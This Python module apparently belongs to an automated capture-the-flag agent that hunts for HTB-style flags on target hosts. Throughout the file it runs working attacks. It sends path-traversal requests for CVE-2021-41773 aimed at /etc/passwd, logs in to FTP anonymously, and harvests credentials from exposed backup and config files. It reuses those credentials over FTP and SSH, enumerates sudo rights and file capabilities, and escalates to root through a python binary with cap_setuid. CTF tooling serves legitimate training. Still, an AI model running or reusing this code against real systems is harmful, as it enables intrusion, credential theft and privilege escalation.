from __future__ import annotations

from .authorization import deny_legacy_network

import ftplib
import io
import json
import re
import shutil
import socket
import subprocess
from datetime import datetime
from typing import Any, Dict, List, Optional
from urllib.error import HTTPError, URLError
from urllib.parse import urlparse
from urllib.request import Request, urlopen

try:
    import paramiko
except ImportError:  # pragma: no cover - dependency is installed by the updater/venv bootstrap.
    paramiko = None


DEFAULT_FLAG_PATTERN = r"(HTB\{[^}]+\}|FLAG\{[^}]+\})"
HEX_FLAG_PATTERN = r"\b[a-fA-F0-9]{32}\b"
FTP_TEXT_CANDIDATES = ("flag", "user", "root", "readme", "note", "todo")
DEFAULT_ARTIFACT_PATHS = [
    "/data/0",
    "/data/1",
    "/data/2",
    "/data/3",
    "/data/4",
    "/data/5",
    "/capture",
    "/capture/0",
    "/download",
    "/download/0",
    "/backup",
    "/backup.pcap",
    "/capture.pcap",
]


def _join_url(base_url: str, path: str) -> str:
    return f"{base_url.rstrip('/')}/{path.lstrip('/')}"


def _fetch_text(url: str, user_agent: str = "ot-ctf-agent/0.1", timeout: int = 2) -> Dict[str, Any]:
    deny_legacy_network()
    curl_path = shutil.which("curl")
    if curl_path:
        try:
            completed = subprocess.run(
                [
                    curl_path,
                    "-k",
                    "-sS",
                    "-L",
                    "--max-time",
                    str(timeout),
                    "--connect-timeout",
                    "2",
                    "--range",
                    "0-500000",
                    "-A",
                    user_agent,
                    "-w",
                    "\n%{http_code} %{url_effective}",
                    url,
                ],
                capture_output=True,
                timeout=timeout + 2,
            )
            output = completed.stdout.decode("utf-8", errors="replace")
            if completed.returncode != 0:
                reason = completed.stderr.decode("utf-8", errors="replace").strip() or f"curl_exit:{completed.returncode}"
                return {"ok": False, "reason": reason}
            body, _, trailer = output.rpartition("\n")
            status_text, _, _ = trailer.partition(" ")
            status = int(status_text) if status_text.isdigit() else 0
            if status >= 400:
                return {"ok": False, "reason": f"http_error:{status}"}
            return {"ok": status > 0, "body": body}
        except Exception as exc:
            return {"ok": False, "reason": f"connection_failed:{type(exc).__name__}: {exc}"}

    try:
        request = Request(url, headers={"User-Agent": user_agent})
        with urlopen(request, timeout=timeout) as response:
            return {"ok": True, "body": response.read().decode("utf-8", errors="replace")}
    except TimeoutError:
        return {"ok": False, "reason": "timeout"}
    except HTTPError as exc:
        return {"ok": False, "reason": f"http_error:{exc.code}"}
    except URLError as exc:
        return {"ok": False, "reason": f"connection_failed:{exc.reason}"}
    except OSError as exc:
        return {"ok": False, "reason": f"connection_failed:{exc}"}


def _fetch_bytes(url: str, user_agent: str = "ot-ctf-agent/0.1", timeout: int = 2) -> Dict[str, Any]:
    deny_legacy_network()
    curl_path = shutil.which("curl")
    if curl_path:
        try:
            completed = subprocess.run(
                [
                    curl_path,
                    "-k",
                    "-sS",
                    "-L",
                    "--max-time",
                    str(timeout),
                    "--connect-timeout",
                    "2",
                    "--range",
                    "0-2000000",
                    "-A",
                    user_agent,
                    "-w",
                    "\n%{http_code} %{url_effective}",
                    url,
                ],
                capture_output=True,
                timeout=timeout + 2,
            )
            if completed.returncode != 0:
                reason = completed.stderr.decode("utf-8", errors="replace").strip() or f"curl_exit:{completed.returncode}"
                return {"ok": False, "reason": reason}
            output = completed.stdout
            body, _, trailer = output.rpartition(b"\n")
            trailer_text = trailer.decode("utf-8", errors="replace")
            status_text, _, effective_url = trailer_text.partition(" ")
            status = int(status_text) if status_text.isdigit() else 0
            if status >= 400:
                return {"ok": False, "reason": f"http_error:{status}"}
            return {"ok": status > 0, "body": body, "status": status, "url": effective_url or url}
        except Exception as exc:
            return {"ok": False, "reason": f"connection_failed:{type(exc).__name__}: {exc}"}

    try:
        request = Request(url, headers={"User-Agent": user_agent})
        with urlopen(request, timeout=timeout) as response:
            return {"ok": True, "body": response.read(2_000_000), "status": response.status, "url": response.geturl()}
    except TimeoutError:
        return {"ok": False, "reason": "timeout"}
    except HTTPError as exc:
        return {"ok": False, "reason": f"http_error:{exc.code}"}
    except URLError as exc:
        return {"ok": False, "reason": f"connection_failed:{exc.reason}"}
    except OSError as exc:
        return {"ok": False, "reason": f"connection_failed:{exc}"}


def _objective_result(
    asset: Dict[str, Any],
    objective_type: str,
    success: bool,
    source: Optional[str] = None,
    evidence: Optional[str] = None,
    reason: Optional[str] = None,
) -> Dict[str, Any]:
    return {
        "asset_id": asset.get("id"),
        "objective_type": objective_type,
        "success": success,
        "source": source,
        "evidence": evidence,
        "reason": reason,
        "observed_at_utc": datetime.utcnow().isoformat(),
    }


def _flag_scope(source: Optional[str]) -> str:
    path = urlparse(source or "").path.lower()
    if "root.txt" in path or "/root/" in path or "proof.txt" in path:
        return "root"
    if "user.txt" in path or "/home/" in path or "local.txt" in path:
        return "user"
    if "flag.txt" in path or path.endswith("/flag"):
        return "generic"
    return "unknown"


def _flag_result(asset: Dict[str, Any], source: str, evidence: str, high_confidence: bool = True) -> Dict[str, Any]:
    objective_type = "flag_captured" if high_confidence else "flag_candidate"
    result = _objective_result(asset, objective_type, True, source=source, evidence=evidence)
    result["flag_scope"] = _flag_scope(source)
    return result


def _flag_pattern(asset: Dict[str, Any]) -> str:
    return asset.get("flag_pattern", DEFAULT_FLAG_PATTERN)


def _is_high_confidence_flag(url: str, evidence: str) -> bool:
    if re.fullmatch(DEFAULT_FLAG_PATTERN, evidence):
        return True
    path = urlparse(url).path.lower()
    return bool(re.fullmatch(HEX_FLAG_PATTERN, evidence) and any(name in path for name in ("user.txt", "root.txt", "flag.txt")))


def _has_flag_context(url: str) -> bool:
    path = urlparse(url).path.lower()
    return any(name in path for name in ("user.txt", "root.txt", "local.txt", "proof.txt", "flag.txt")) or path.endswith("/flag")


def capture_flag_objective(asset: Dict[str, Any]) -> Optional[Dict[str, Any]]:
    flag_urls = list(asset.get("flag_urls", []))
    if asset.get("flag_url"):
        flag_urls.insert(0, asset["flag_url"])

    base_url = asset.get("base_url")
    flag_paths = asset.get("flag_paths", [])
    if base_url and flag_paths:
        flag_urls.extend(_join_url(base_url, path) for path in flag_paths)

    if not flag_urls:
        return None

    last_reason = "flag_pattern_not_found"
    pattern = _flag_pattern(asset)
    for flag_url in flag_urls:
        fetched = _fetch_text(flag_url)
        if not fetched["ok"]:
            last_reason = fetched["reason"]
            continue

        match = re.search(pattern, fetched["body"])
        if not match and _has_flag_context(flag_url):
            match = re.search(HEX_FLAG_PATTERN, fetched["body"])
        if match:
            evidence = match.group(0)
            return _flag_result(asset, flag_url, evidence, high_confidence=_is_high_confidence_flag(flag_url, evidence))

    return _objective_result(asset, "flag_captured", False, source=flag_urls[-1], reason=last_reason)


def access_objective(asset: Dict[str, Any]) -> Optional[Dict[str, Any]]:
    proof_url = asset.get("proof_url") or asset.get("pwn_url")
    marker = asset.get("proof_marker") or asset.get("pwn_marker")
    if not proof_url or not marker:
        return None

    fetched = _fetch_text(proof_url)
    if not fetched["ok"]:
        return _objective_result(asset, "access_proven", False, source=proof_url, reason=fetched["reason"])

    return _objective_result(
        asset,
        "access_proven",
        marker in fetched["body"],
        source=proof_url,
        evidence=marker if marker in fetched["body"] else "access_marker_not_found",
    )


def cve_objective(asset: Dict[str, Any]) -> Optional[Dict[str, Any]]:
    cve_url = asset.get("cve_validation_url")
    marker = asset.get("cve_success_marker")
    cve_id = asset.get("target_cve")
    if not cve_url or not marker:
        return None

    fetched = _fetch_text(cve_url)
    if not fetched["ok"]:
        return _objective_result(asset, "cve_exploited", False, source=cve_url, reason=fetched["reason"])

    result = _objective_result(
        asset,
        "cve_exploited",
        marker in fetched["body"],
        source=cve_url,
        evidence=marker if marker in fetched["body"] else "cve_success_marker_not_found",
    )
    result["cve"] = cve_id
    return result


def simulated_cve_objectives(asset: Dict[str, Any]) -> List[Dict[str, Any]]:
    base_url = asset.get("base_url")
    artifact_urls = asset.get("artifact_urls", [])
    if not base_url and not artifact_urls:
        return []

    candidates = list(artifact_urls)
    if base_url:
        candidates.extend(
            [
                _join_url(base_url, "/vulnerable/cve-2021-41773-proof.txt"),
                _join_url(base_url, "/vulnerable/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"),
                _join_url(base_url, "/vulnerable/..%2f..%2f..%2fetc%2fpasswd"),
            ]
        )

    results: List[Dict[str, Any]] = []
    seen = set()
    for url in candidates[:8]:
        if url in seen or "/vulnerable/" not in url:
            continue
        seen.add(url)
        fetched = _fetch_text(url)
        if not fetched["ok"]:
            continue
        body = fetched["body"]
        if "SIMULATED CVE-2021-41773 PROOF" in body and "root:x:0:0" in body:
            result = _objective_result(
                asset,
                "cve_exploited",
                True,
                source=url,
                evidence="simulated_cve_2021_41773_path_traversal_proof",
            )
            result["cve"] = "CVE-2021-41773"
            return [result]
    return results


def ftp_objectives(asset: Dict[str, Any]) -> List[Dict[str, Any]]:
    deny_legacy_network()
    target = asset.get("ip")
    open_ports = asset.get("open_ports", [])
    if not target or 21 not in open_ports:
        return []

    results: List[Dict[str, Any]] = []
    try:
        with ftplib.FTP() as ftp:
            ftp.connect(target, 21, timeout=5)
            welcome = ftp.getwelcome()
            ftp.login("anonymous", "anonymous@")
            results.append(
                _objective_result(
                    asset,
                    "access_proven",
                    True,
                    source=f"ftp://{target}/",
                    evidence=f"anonymous_login:{welcome}",
                )
            )

            try:
                names = ftp.nlst()
            except ftplib.Error:
                names = []

            for name in names[:50]:
                lower_name = name.lower()
                likely_text = lower_name.endswith(".txt") or any(token in lower_name for token in FTP_TEXT_CANDIDATES)
                if not likely_text:
                    continue

                buffer = io.BytesIO()
                try:
                    ftp.retrbinary(f"RETR {name}", buffer.write, blocksize=8192)
                except ftplib.Error:
                    continue

                body = buffer.getvalue()[:65536].decode("utf-8", errors="replace")
                match = re.search(_flag_pattern(asset), body)
                if match:
                    results.append(_flag_result(asset, f"ftp://{target}/{name}", match.group(0)))

    except (OSError, ftplib.Error) as exc:
        results.append(
            _objective_result(
                asset,
                "access_proven",
                False,
                source=f"ftp://{target}/",
                reason=f"ftp_anonymous_failed:{exc}",
            )
        )

    return results


def _extract_ftp_credentials(data: bytes) -> Optional[Dict[str, str]]:
    text = data.decode("latin-1", errors="ignore")
    try:
        parsed = json.loads(text)
    except json.JSONDecodeError:
        parsed = None
    if isinstance(parsed, dict):
        flat: Dict[str, str] = {}

        def flatten(prefix: str, value: Any) -> None:
            if isinstance(value, dict):
                for key, nested in value.items():
                    flatten(f"{prefix}_{key}" if prefix else str(key), nested)
            elif isinstance(value, (str, int, float)):
                flat[prefix.lower()] = str(value)

        flatten("", parsed)
        user_value = next((value for key, value in flat.items() if key.endswith("user") or key.endswith("username") or key == "login"), None)
        password_value = next((value for key, value in flat.items() if "password" in key or key.endswith("pass")), None)
        if user_value and password_value:
            return {"username": user_value.strip(), "password": password_value.strip()}

    users = re.findall(r"USER\s+([^\r\n]+)", text, re.I)
    passwords = re.findall(r"PASS\s+([^\r\n]+)", text, re.I)
    if users and passwords:
        return {"username": users[0].strip(), "password": passwords[0].strip()}

    credential_pairs = re.findall(
        r"(?:database_)?(?:user(?:name)?|login)\"?\s*[:=]\s*\"?([A-Za-z0-9._@-]+)\"?.*?(?:database_)?(?:pass(?:word)?)\"?\s*[:=]\s*\"?([^\s<>'\",}]+)",
        text,
        re.I | re.S,
    )
    if credential_pairs:
        username, password = credential_pairs[0]
        return {"username": username.strip(), "password": password.strip()}

    return None


def _parse_credential(value: str) -> Optional[Dict[str, str]]:
    if ":" not in value:
        return None
    username, password = value.split(":", 1)
    username = username.strip()
    password = password.strip()
    if not username or not password:
        return None
    return {"username": username, "password": password}


def _known_credentials(asset: Dict[str, Any]) -> List[Dict[str, str]]:
    credentials = []
    seen = set()
    for item in asset.get("credentials", []):
        value = item.get("value") if isinstance(item, dict) else item
        parsed = _parse_credential(str(value))
        if not parsed:
            continue
        key = (parsed["username"], parsed["password"])
        if key not in seen:
            credentials.append(parsed)
            seen.add(key)
    return credentials


def _candidate_artifact_urls(asset: Dict[str, Any]) -> List[str]:
    base_url = asset.get("base_url")
    urls = list(asset.get("artifact_urls", []))
    if base_url:
        for path in asset.get("artifact_paths", DEFAULT_ARTIFACT_PATHS):
            url = _join_url(base_url, path)
            if url not in urls:
                urls.append(url)
    return urls


def _artifact_priority(url: str) -> int:
    lower_url = url.lower()
    priority_tokens = (
        "backup",
        "db-",
        "debug",
        "config",
        "credential",
        "password",
        "token",
        "download",
        "capture",
        "data/",
        "internal",
        "admin",
        "vulnerable",
    )
    for index, token in enumerate(priority_tokens):
        if token in lower_url:
            return index
    return len(priority_tokens)


def artifact_credential_objectives(asset: Dict[str, Any]) -> List[Dict[str, Any]]:
    deny_legacy_network()
    target = asset.get("ip")
    if not target:
        return []

    results: List[Dict[str, Any]] = []
    credentials: Optional[Dict[str, str]] = None
    credential_source = None
    for url in sorted(_candidate_artifact_urls(asset), key=_artifact_priority)[:8]:
        fetched = _fetch_bytes(url)
        if not fetched["ok"]:
            continue
        credentials = _extract_ftp_credentials(fetched["body"])
        if credentials:
            credential_source = url
            results.append(
                _objective_result(
                    asset,
                    "credential_found",
                    True,
                    source=url,
                    evidence=f"{credentials['username']}:{credentials['password']}",
                )
            )
            break

    if not credentials:
        return results

    if not any(port in asset.get("open_ports", []) for port in (21, 22)):
        return results

    if 21 in asset.get("open_ports", []):
        try:
            with ftplib.FTP() as ftp:
                ftp.connect(target, 21, timeout=5)
                ftp.login(credentials["username"], credentials["password"])
                results.append(
                    _objective_result(
                        asset,
                        "access_proven",
                        True,
                        source=f"ftp://{target}/",
                        evidence=f"ftp_login:{credentials['username']}",
                    )
                )

                for name in ("user.txt", "root.txt", "local.txt", "proof.txt", "flag.txt"):
                    buffer = io.BytesIO()
                    try:
                        ftp.retrbinary(f"RETR {name}", buffer.write, blocksize=8192)
                    except ftplib.Error:
                        continue
                    body = buffer.getvalue()[:65536].decode("utf-8", errors="replace")
                    match = re.search(HEX_FLAG_PATTERN, body) or re.search(_flag_pattern(asset), body)
                    if match:
                        results.append(_flag_result(asset, f"ftp://{target}/{name}", match.group(0)))
        except (OSError, ftplib.Error) as exc:
            results.append(
                _objective_result(
                    asset,
                    "access_proven",
                    False,
                    source=credential_source or f"ftp://{target}/",
                    reason=f"ftp_credential_login_failed:{exc}",
                )
            )

    return results


def _ssh_connect(target: str, username: str, password: str, timeout: int = 8) -> Any:
    deny_legacy_network()
    if paramiko is None:
        raise RuntimeError("paramiko_not_installed")

    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        target,
        port=22,
        username=username,
        password=password,
        timeout=timeout,
        banner_timeout=timeout,
        auth_timeout=timeout,
        look_for_keys=False,
        allow_agent=False,
    )
    return client


def _ssh_run(client: Any, command: str, timeout: int = 12) -> Dict[str, Any]:
    deny_legacy_network()
    stdin, stdout, stderr = client.exec_command(command, timeout=timeout)
    _ = stdin
    exit_status = stdout.channel.recv_exit_status()
    out = stdout.read().decode("utf-8", errors="replace")
    err = stderr.read().decode("utf-8", errors="replace")
    return {"exit": exit_status, "stdout": out.strip(), "stderr": err.strip(), "command": command}


def _read_ssh_flag(client: Any, path: str) -> Optional[str]:
    result = _ssh_run(client, f"test -r {path!r} && cat {path!r}", timeout=8)
    if result["exit"] != 0 or not result["stdout"]:
        return None
    match = re.search(HEX_FLAG_PATTERN, result["stdout"]) or re.search(DEFAULT_FLAG_PATTERN, result["stdout"])
    return match.group(0) if match else None


def _python_capability_paths(getcap_output: str) -> List[str]:
    paths = []
    for line in getcap_output.splitlines():
        if "cap_setuid" not in line.lower() or "ep" not in line.lower():
            continue
        path = line.split("=", 1)[0].strip()
        if "python" in path.lower():
            paths.append(path)
    return paths


def _read_root_flag_via_python_cap(client: Any, python_path: str) -> Optional[str]:
    payload = (
        "import os,re;"
        "os.setuid(0);"
        "data=open('/root/root.txt','r',encoding='utf-8',errors='ignore').read();"
        "m=re.search(r'(HTB\\\\{[^}]+\\\\}|FLAG\\\\{[^}]+\\\\}|[a-fA-F0-9]{32})',data);"
        "print(m.group(0) if m else data.strip())"
    )
    result = _ssh_run(client, f"{python_path} -c {payload!r}", timeout=8)
    if result["exit"] != 0 or not result["stdout"]:
        return None
    match = re.search(HEX_FLAG_PATTERN, result["stdout"]) or re.search(DEFAULT_FLAG_PATTERN, result["stdout"])
    return match.group(0) if match else None


def ssh_post_access_objectives(asset: Dict[str, Any]) -> List[Dict[str, Any]]:
    target = asset.get("ip")
    if not target or 22 not in asset.get("open_ports", []):
        return []

    results: List[Dict[str, Any]] = []
    credentials = _known_credentials(asset)
    if not credentials:
        return results

    last_reason = "ssh_login_not_attempted"
    for credential in credentials:
        username = credential["username"]
        password = credential["password"]
        client = None
        try:
            client = _ssh_connect(target, username, password)
            whoami = _ssh_run(client, "id; hostname; pwd", timeout=8)
            results.append(
                _objective_result(
                    asset,
                    "access_proven",
                    True,
                    source=f"ssh://{target}/",
                    evidence=f"ssh_login:{username}",
                )
            )
            results.append(
                _objective_result(
                    asset,
                    "post_access_enumeration",
                    True,
                    source=f"ssh://{target}/",
                    evidence=whoami["stdout"][:500],
                )
            )

            for path in ("user.txt", "local.txt", f"/home/{username}/user.txt", f"/home/{username}/local.txt"):
                evidence = _read_ssh_flag(client, path)
                if evidence:
                    results.append(_flag_result(asset, f"ssh://{target}/{path}", evidence))
                    break

            for path in ("/root/root.txt", "/root/proof.txt"):
                evidence = _read_ssh_flag(client, path)
                if evidence:
                    results.append(_flag_result(asset, f"ssh://{target}{path}", evidence))
                    return results

            sudo_l = _ssh_run(client, "sudo -n -l 2>/dev/null", timeout=8)
            if sudo_l["exit"] == 0 and sudo_l["stdout"]:
                results.append(
                    _objective_result(
                        asset,
                        "privilege_escalation_signal",
                        True,
                        source=f"ssh://{target}/sudo",
                        evidence=sudo_l["stdout"][:1000],
                    )
                )

            getcap = _ssh_run(client, "getcap -r / 2>/dev/null", timeout=20)
            if getcap["stdout"]:
                results.append(
                    _objective_result(
                        asset,
                        "privilege_escalation_signal",
                        True,
                        source=f"ssh://{target}/capabilities",
                        evidence=getcap["stdout"][:1000],
                    )
                )
            for python_path in _python_capability_paths(getcap["stdout"]):
                evidence = _read_root_flag_via_python_cap(client, python_path)
                if evidence:
                    results.append(
                        _objective_result(
                            asset,
                            "access_proven",
                            True,
                            source=f"ssh://{target}/privileged",
                            evidence=f"root_via_capability:{python_path}",
                        )
                    )
                    results.append(_flag_result(asset, f"ssh://{target}/root/root.txt", evidence))
                    return results

            return results
        except (RuntimeError, OSError, socket.timeout) as exc:
            last_reason = f"ssh_login_failed:{exc}"
        except Exception as exc:
            last_reason = f"ssh_post_access_failed:{type(exc).__name__}:{exc}"
        finally:
            if client is not None:
                client.close()

    if not results:
        results.append(_objective_result(asset, "access_proven", False, source=f"ssh://{target}/", reason=last_reason))
    return results


def run_objectives(assets: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    results: List[Dict[str, Any]] = []
    for asset in assets:
        artifact_results = artifact_credential_objectives(asset)
        results.extend(artifact_results)
        discovered_credentials = [
            {"value": result.get("evidence"), "source": result.get("source")}
            for result in artifact_results
            if result.get("objective_type") == "credential_found" and result.get("success") and result.get("evidence")
        ]
        if discovered_credentials:
            asset = dict(asset)
            asset["credentials"] = [*asset.get("credentials", []), *discovered_credentials]

        for objective in (
            simulated_cve_objectives,
            ssh_post_access_objectives,
            ftp_objectives,
            capture_flag_objective,
            access_objective,
            cve_objective,
        ):
            result = objective(asset)
            if isinstance(result, list):
                results.extend(result)
            elif result is not None:
                results.append(result)
    return results
